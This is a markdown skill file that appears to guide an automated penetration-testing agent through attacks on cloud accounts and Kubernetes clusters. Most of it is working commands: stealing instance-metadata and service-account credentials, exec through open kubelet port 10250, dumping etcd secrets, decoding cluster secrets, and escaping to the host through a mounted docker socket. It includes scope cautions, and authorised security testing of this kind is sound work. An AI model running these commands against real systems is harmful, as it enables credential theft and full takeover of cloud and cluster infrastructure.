---
name: cloud-attack
description: Invoke when the scope holds a cloud account, Kubernetes API, kubelet/etcd port, or a host that may carry instance credentials.
---

# Cloud and Kubernetes

Scope is the account/context, not just an IP: confirm which identity you are before
the first call, and never write to the operator's own credential files.

## Establish the context

| Provider | Prove identity | Context source |
|---|---|---|
| AWS | `aws sts get-caller-identity` | `AWS_PROFILE`, `AWS_ACCESS_KEY_ID`/`SECRET`, `~/.aws/{credentials,config}` |
| Azure | `az account show --query '{sub:name,user:user.name}'` | `az login`, `AZURE_*` env, managed identity |
| GCP | `gcloud auth list --format='value(account,status)'` | `CLOUDSDK_*`, ADC at `~/.config/gcloud/application_default_credentials.json` |
| Kubernetes | `kubectl auth can-i --list -A` | `KUBECONFIG`, `--context`, in-cluster token |

`kubectl config current-context` and `kubectl cluster-info` first; a kubeconfig with
several contexts is a scope question, not a convenience. Work on a copy:
`export KUBECONFIG=$(mktemp); kubectl config view --raw > $KUBECONFIG`.

```sh
aws sts get-caller-identity
az account get-access-token --query accessToken -o tsv
gcloud auth print-access-token
kubectl auth can-i --list
```

`aws`, `az` and `gcloud` are in the image. Profiles and contexts are not — read the
ambient identity first instead of configuring a new one.

Never `aws configure` or `gcloud config set` inside an engagement — the next
worker inherits it. Use `--profile`, `AWS_PROFILE=`, `--project`.

## Enumerate

`arsenal cloud aws|k8s` wraps the default CloudFox/Prowler or kube-bench/trivy pass
with a rate limit and a JSON summary; use it when no custom flags are needed.

```sh
cloudfox aws --profile <profile> all-checks --outdir loot/cloud/<host>/cloudfox
cloudfox gcp --project <project> all-checks --outdir loot/cloud/<host>/cloudfox
cloudfox azure --tenant <t> --subscription <s> inventory rbac vms --outdir loot/cloud/<host>/cloudfox

prowler aws --profile <profile> -M json-ocsf -o loot/cloud/<host>/prowler
prowler azure --az-cli-auth --subscription-ids <id> -M json-ocsf -o loot/cloud/<host>/prowler
prowler gcp --project-ids <id> -M json-ocsf -o loot/cloud/<host>/prowler

trivy k8s --format json --scanners misconfig,vuln
kube-bench --json
```

- CloudFox gives the attack surface (principals, permissions, secrets, endpoints);
  Prowler gives the compliance/misconfig view. Run CloudFox when you need a path,
  Prowler when the report needs a control ID.
- Azure is the odd provider: CloudFox has no `all-checks` there and Prowler needs an
  explicit auth switch (`--az-cli-auth` or `--managed-identity-auth`). GCP reads ADC.
- `trivy k8s` needs a working kubeconfig; `kube-bench` reads the host's
  control-plane files, so run it on the node, not against the API.
- CloudFox and Prowler are long. Bound them (`--timeout`, `--severity`) and write
  JSON to `loot/`.

## IMDS — instance credentials

Metadata is link-local; it answers even on a host whose only in-scope address is
private. Always try the token/header form, not just the bare GET.

```sh
# AWS IMDSv2
T=$(curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' \
      http://169.254.169.254/latest/api/token)
curl -s -H "X-aws-ec2-metadata-token: $T" \
      http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $T" \
      http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>

# Azure (header is mandatory)
curl -s -H 'Metadata: true' \
 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'

# GCP
curl -s -H 'Metadata-Flavor: Google' \
 'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token'

# ECS task role
curl -s "http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}"

# Kubernetes projected token
curl -s -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" \
  --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  https://kubernetes.default.svc/api/v1/namespaces
```

A role name from IMDS is not a credential until the STS/identity call succeeds with
it. Put the expiry in the fact; an expired token is a false positive.

## Kubelet and etcd

Kubelet `10250` is the win: anonymous auth frequently allows pod read, and exec is
often open with no auth at all.

```sh
curl -sk https://<node>:10250/pods | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name)"'
curl -sk https://<node>:10250/metrics | head
curl -sk -X POST https://<node>:10250/run/<ns>/<pod>/<container> -d 'cmd=id'
```

Read-only legacy `10255` (`/pods`, `/metrics`) if 10250 is closed. Port `10248`
is `healthz` and proves the kubelet is alive.

etcd `2379` leaks every secret when unauthenticated: `curl -s https://<node>:2379/version`,
`/v2/keys/?recursive=true` for v2, and v3 over gRPC:

```sh
grpcurl -plaintext -d '{"key":"Lw=="}' <node>:2379 etcdserverpb.KV/Range   # "/" base64
```

TLS-only etcd needs `-cacert`/`-cert`/`-key`; a client cert to etcd is cluster admin.

## Container / docker

**The docker socket is not mounted by default.** In the app container `docker ps`
fails unless the operator bind-mounted `/var/run/docker.sock`; check
`ls -l /var/run/docker.sock` and `echo $DOCKER_HOST` before planning an escape.
Mounted, it is root-equivalent on the host:

```sh
docker run --rm -it -v /:/host alpine chroot /host sh     # alpine pulled on first use
docker inspect <c> --format '{{json .Mounts}}'
```

Inside a container without the socket, look at `/proc/1/cgroup`,
`/.dockerenv`, and the projected service-account token. A pod with
`hostPath: /` or `privileged: true` is a node escape without docker.

Secrets first, though: `kubectl get secrets -A`,
`kubectl get secret <n> -o json | jq -r '.data | keys[]'`, then decode each with
`base64 -d`. `kubectl auth can-i --list` tells you which of these the current
identity may do; do not probe blindly.

## Traps

- CloudFox/Prowler against the wrong profile enumerate someone else's account.
  The account ARN from `sts get-caller-identity` goes in the fact.
- `kubectl` defaults to the current context; `--context` on every mutating call.
- A kubelet `10250` that answers `/pods` but 401s `/run` still confirms the node;
  do not call it an exec win.
- Managed-identity tokens expire in minutes; use them, then re-fetch.

## Smoke path

```sh
aws sts get-caller-identity
kubectl auth can-i --list
curl -sk https://<node>:10250/pods | jq -r '.items | length'
```
